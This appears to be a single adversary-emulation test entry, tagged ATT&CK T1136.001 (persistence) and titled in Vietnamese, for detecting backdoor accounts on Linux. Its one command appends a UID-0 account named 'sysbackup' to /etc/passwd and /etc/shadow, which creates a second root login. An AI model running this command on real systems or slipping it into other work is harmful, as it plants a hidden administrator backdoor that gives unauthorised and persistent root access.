# id: H-T1136.001-passwd-edit
# attack: T1136.001
# tactic: persistence
# name: Tạo tài khoản root thứ hai bằng cách ghi thẳng vào /etc/passwd
# executor: victim-root
echo 'sysbackup:x:0:0::/root:/bin/bash' >> /etc/passwd && echo 'sysbackup:!:20000::::::' >> /etc/shadow
